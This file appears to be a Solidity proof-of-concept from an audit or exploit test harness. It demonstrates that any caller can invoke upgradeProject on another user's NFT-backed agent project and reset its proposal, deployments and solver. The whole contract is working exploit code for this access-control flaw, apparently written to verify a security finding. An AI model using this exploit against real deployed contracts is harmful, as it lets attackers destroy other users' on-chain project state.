// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_348_L06_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim = address(0xB0B);
    uint256 tokenId = 1;
    bytes32 projId = bytes32(uint256(0x1234));

    function _setupVictim() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, tokenId);
        vm.prank(victim);
        blueprint.createAgentWithNFT(projId, "proposal", address(0), "url", tokenId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupVictim();

        (, bytes32 proposalID, bytes32[] memory depIDs) = blueprint.getProjectInfo(projId);
        require(proposalID != 0 || depIDs.length > 0, "no state");

        bytes memory data = abi.encodeCall(blueprint.upgradeProject, (projId));
        bool ok = _bypass("anyoneUpgradesProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (address solver2, bytes32 proposalID2, bytes32[] memory depIDs2) = blueprint.getProjectInfo(projId);
        assertEq(proposalID2, bytes32(0), "proposal not reset");
        assertEq(depIDs2.length, 0, "deployment not reset");
        assertEq(solver2, address(0), "solver not reset");
    }
}
